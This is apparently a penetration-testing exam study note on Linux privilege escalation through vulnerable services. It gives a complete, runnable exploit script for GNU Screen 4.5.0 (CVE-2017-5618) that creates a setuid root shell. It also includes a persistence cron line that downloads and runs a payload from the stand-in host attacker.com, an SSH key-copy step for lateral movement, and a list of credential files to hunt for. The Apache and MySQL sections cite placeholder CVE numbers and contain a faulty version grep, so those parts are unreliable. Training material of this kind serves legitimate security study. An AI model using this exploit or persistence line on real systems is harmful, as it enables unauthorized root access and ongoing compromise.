---
tags:
  - cpts
  - penetration-testing
  - vulnerable-services

date: "2023-11-15"
status: complete
difficulty: intermediate
---

# ⚙️ Vulnerable Services

> **🎯 Objective:** Identify and exploit services with known vulnerabilities to achieve privilege escalation.

---

## 📋 Overview

Vulnerable services can provide direct privilege escalation opportunities. Identifying outdated software versions combined with known exploits often results in immediate root access.

**Key Concepts:**
- Version identification
- Exploit matching
- Privilege escalation vectors

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Common vulnerable services
apache2 -v
nginx -v
mysql --version
ssh -V
sudo -V

# Service status
systemctl list-units --type=service --state=running
ps aux | grep -E "(apache|nginx|mysql|screen)"
```

### Service-Specific Enumeration
```bash
# Installed package versions
dpkg -l | grep -E "(screen|apache|nginx|mysql)"
rpm -qa | grep -E "(screen|apache|nginx|mysql)"  # RHEL/CentOS

# Specific package info
dpkg -l screen
apt show screen
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Screen version 4.5.0 | Direct root exploit possible | Critical |
| Apache < 2.4.30 | Various module vulnerabilities | High |
| MySQL/MariaDB running as root | UDF exploitation possible | Medium |
| Sudo < 1.9.5 | Multiple CVEs available | High |

### Misconfiguration Checklist
- [ ] Screen version 4.5.0 detected
- [ ] Apache version less than 2.4.30
- [ ] MySQL/MariaDB running as root
- [ ] Sudo version less than 1.9.5

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Screen 4.5.0 (CVE-2017-5618)
```bash
# Download/create screen exploit
cat << 'EOF' > screen_exploit.sh
#!/bin/bash
echo "~ gnu/screenroot ~"
echo "[+] First, we create our shell and library..."
cat << 'LIBEOF' > /tmp/libhax.c
#include <stdio.h>
#include <sys/types.h>
#include <unistd.h>
#include <sys/stat.h>
__attribute__ ((__constructor__))
void dropshell(void){
    chown("/tmp/rootshell", 0, 0);
    chmod("/tmp/rootshell", 04755);
    unlink("/etc/ld.so.preload");
    printf("[+] done!\n");
}
LIBEOF
gcc -fPIC -shared -ldl -o /tmp/libhax.so /tmp/libhax.c
rm -f /tmp/libhax.c
cat << 'SHELLEOF' > /tmp/rootshell.c
#include <stdio.h>
int main(void){
    setuid(0);
    setgid(0);
    seteuid(0);
    setegid(0);
    execvp("/bin/sh", NULL, NULL);
}
SHELLEOF
gcc -o /tmp/rootshell /tmp/rootshell.c
rm -f /tmp/rootshell.c
echo "[+] Now we create our /etc/ld.so.preload file..."
cd /etc
umask 000
screen -D -m -L ld.so.preload echo -ne "\x0a/tmp/libhax.so"
echo "[+] Triggering..."
screen -ls
/tmp/rootshell
EOF

# Execute exploit
chmod +x screen_exploit.sh
./screen_exploit.sh
```

### Attack Vector 2: Apache < 2.4.30 (CVE-XXXX)
```bash
# Check for vulnerable modules
apache2 -M
nginx -T

# Look for known vulnerable versions
apache2 -v | grep -E "(2.2|2.4.0-2.4.29)"
```

### Attack Vector 3: MySQL/MariaDB running as root (CVE-YYYY)
```bash
# Version check for known CVEs
mysql --version | grep -E "(5.1|5.5|5.6)"

# User-defined functions (UDF) exploitation
# If MySQL runs as root
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Screen 4.5.0
./screen_exploit.sh

# Sudo vulnerabilities  
# CVE-2021-4034, CVE-2021-3156, etc.

# Apache modules
# mod_rewrite, mod_ssl vulnerabilities

# Custom services
# Often have poor security practices
```

### Persistence & Lateral Movement
```bash
# Create cron job for persistence
echo "*/5 * * * * /bin/bash -c 'cd /tmp && wget http://attacker.com/payload.sh && bash payload.sh'" > /etc/cron.d/persistence

# Move laterally using SSH keys or stolen credentials
ssh-copy-id user@target_ip
```

---

## 🗺️ Exam Mental Model

```text
Vulnerable Services -> Version Identification -> Exploit Matching -> Privilege Escalation
```

> [!SUCCESS] Vulnerable Services Rule of Thumb
> Always check for outdated versions and known vulnerabilities before attempting exploitation.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Screen 4.5.0 | Monitor `/etc/ld.so.preload` changes | Update to latest version |
| Apache < 2.4.30 | Log module requests and errors | Disable or update vulnerable modules |
| MySQL/MariaDB as root | Audit DB permissions | Run services with least privileges |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Always check for outdated software versions.
> 2. Use version-specific exploits to achieve privilege escalation.
> 3. Monitor critical files and configurations for changes.

---

## 🔗 Related Topics

- [[CVE Research]]
- [[Privilege Escalation Techniques]]
- [[Service Enumeration]]

---

## 🧪 Practice

- [ ] HTB Room: Vulnerable Services
- [ ] CTF Challenge: Exploit Apache < 2.4.30
- [ ] Reproduce exploit manually without tools